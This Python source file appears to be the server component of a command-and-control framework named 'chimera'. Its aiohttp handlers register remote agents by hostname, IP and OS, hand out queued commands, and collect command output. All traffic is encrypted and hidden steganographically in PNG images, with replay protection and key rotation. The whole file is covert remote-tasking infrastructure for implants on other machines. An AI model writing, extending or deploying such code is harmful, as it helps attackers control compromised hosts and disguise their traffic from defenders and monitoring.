from __future__ import annotations

import io
import json
import logging
from typing import Any, Optional

from aiohttp import web
from PIL import Image

from chimera import crypto, stego
from chimera.protocol import Envelope, MessageType, parse_legacy_or_v1, validate_timestamp
from chimera.middleware import NonceCache
from chimera.services.agent import AgentService
from chimera.services.task import TaskService

logger = logging.getLogger(__name__)


class APIHandler:
    def __init__(
        self,
        agent_service: AgentService,
        task_service: TaskService,
        key: bytes,
        key_prev: bytes | None,
        replay_window_s: int,
        nonce_cache: NonceCache,
        carrier_loader: Any,
    ) -> None:
        self._agent_service = agent_service
        self._task_service = task_service
        self._key = key
        self._key_prev = key_prev
        self._replay_window_s = replay_window_s
        self._nonce_cache = nonce_cache
        self._carrier_loader = carrier_loader

    def _check_replay(self, nonce: str, timestamp_ms: int) -> Optional[web.Response]:
        if not nonce:
            return web.Response(status=400, text="Protocol violation: Nonce required (v1+)")
            
        if not validate_timestamp(timestamp_ms, self._replay_window_s):
            logger.warning("replay_rejected reason=timestamp delta=%d", timestamp_ms)
            return web.Response(status=403, text="Request timestamp outside allowed window")
            
        if self._nonce_cache.seen(nonce):
            logger.warning("replay_rejected reason=nonce_reuse nonce=%s", nonce)
            return web.Response(status=403, text="Duplicate nonce — replay rejected")
            
        self._nonce_cache.add(nonce)
        self._nonce_cache.evict_expired(self._replay_window_s)
        return None

    def _decrypt_and_parse(self, encrypted: bytes) -> tuple[dict[str, Any], str, int]:
        fallback_keys = []
        if self._key_prev:
            fallback_keys.append(self._key_prev)
            
        decrypted = crypto.decrypt(encrypted, self._key, fallback_keys=fallback_keys)
        version, payload, nonce = parse_legacy_or_v1(decrypted)
        
        # STRICT ENFORCEMENT: Reject Legacy (version 0)
        if version < 1:
            raise ValueError("Protocol violation: Legacy (v0) clients are not supported. Upgrade agent.")
            
        timestamp_ms = 0
        if version >= 1:
            try:
                raw = json.loads(decrypted)
                timestamp_ms = raw.get("ts", 0)
            except json.JSONDecodeError:
                raise ValueError("Invalid JSON in envelope")
                
        return payload, nonce, timestamp_ms

    async def handle_beacon(self, request: web.Request) -> web.Response:
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)

            payload, nonce, timestamp_ms = self._decrypt_and_parse(encrypted)

            replay_err = self._check_replay(nonce, timestamp_ms)
            if replay_err:
                return replay_err

            agent_id = payload["id"]
            hostname = payload.get("hostname", "unknown")
            ip = request.remote or "0.0.0.0"
            os_info = payload.get("os", "unknown")

            await self._agent_service.register(agent_id, hostname, ip, os_info)
            return web.Response(status=200, text="OK")

        except Exception as exc:
            logger.exception("Beacon error")
            return web.Response(status=400, text=str(exc))

    async def handle_task(self, request: web.Request) -> web.Response:
        agent_id = request.match_info["agent_id"]
        
        cmd = await self._task_service.lease_task(agent_id)
        if cmd is None:
            return web.Response(status=204)

        cmd_id, command = cmd

        envelope = Envelope.create(
            msg_type=MessageType.TASK,
            payload={"cmd_id": cmd_id, "command": command},
        )
        encrypted = crypto.encrypt(envelope.to_bytes(), self._key)

        carrier = self._carrier_loader()
        stego_img = stego.embed(carrier, encrypted)

        buf = io.BytesIO()
        stego_img.save(buf, format="PNG")
        buf.seek(0)
        return web.Response(body=buf.read(), content_type="image/png")

    async def handle_ack(self, request: web.Request) -> web.Response:
        agent_id = request.match_info["agent_id"]
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)
            payload, nonce, timestamp_ms = self._decrypt_and_parse(encrypted)
            
            replay_err = self._check_replay(nonce, timestamp_ms)
            if replay_err: return replay_err

            cmd_id = payload.get("cmd_id")
            if cmd_id:
                await self._task_service.ack_task(agent_id, cmd_id)
            
            return web.Response(status=200, text="OK")
        except Exception as exc:
            logger.error(f"Ack failed: {exc}")
            return web.Response(status=400, text=str(exc))

    async def handle_start(self, request: web.Request) -> web.Response:
        agent_id = request.match_info["agent_id"]
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)
            payload, nonce, timestamp_ms = self._decrypt_and_parse(encrypted)

            replay_err = self._check_replay(nonce, timestamp_ms)
            if replay_err: return replay_err

            cmd_id = payload.get("cmd_id")
            if cmd_id:
                await self._task_service.start_task(agent_id, cmd_id)

            return web.Response(status=200, text="OK")
        except Exception as exc:
             logger.error(f"Start failed: {exc}")
             return web.Response(status=400, text=str(exc))

    async def handle_result(self, request: web.Request) -> web.Response:
        agent_id = request.match_info["agent_id"]
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)

            payload, nonce, timestamp_ms = self._decrypt_and_parse(encrypted)

            replay_err = self._check_replay(nonce, timestamp_ms)
            if replay_err:
                return replay_err

            cmd_id = payload.get("cmd_id")
            if not cmd_id:
                 return web.Response(status=400, text="Missing cmd_id")
                 
            output = payload.get("output", "")

            await self._task_service.submit_result(agent_id, cmd_id, output)
            return web.Response(status=200, text="OK")

        except Exception as exc:
            logger.exception("Result error")
            return web.Response(status=400, text=str(exc))

    async def handle_health(self, request: web.Request) -> web.Response:
        try:
            agents = await self._agent_service.get_all()
            depth = await self._task_service.queue_depth()
            return web.json_response({
                "status": "ok",
                "agents": len(agents),
                "queue_depth": depth,
            })
        except Exception:
            return web.json_response({"status": "error"}, status=503)


def register_routes(app: web.Application, handler: APIHandler) -> None:
    app.router.add_post("/beacon", handler.handle_beacon)
    app.router.add_get("/task/{agent_id}", handler.handle_task)
    app.router.add_post("/task/{agent_id}/ack", handler.handle_ack)
    app.router.add_post("/task/{agent_id}/start", handler.handle_start)
    app.router.add_post("/result/{agent_id}", handler.handle_result)
    app.router.add_get("/healthz", handler.handle_health)
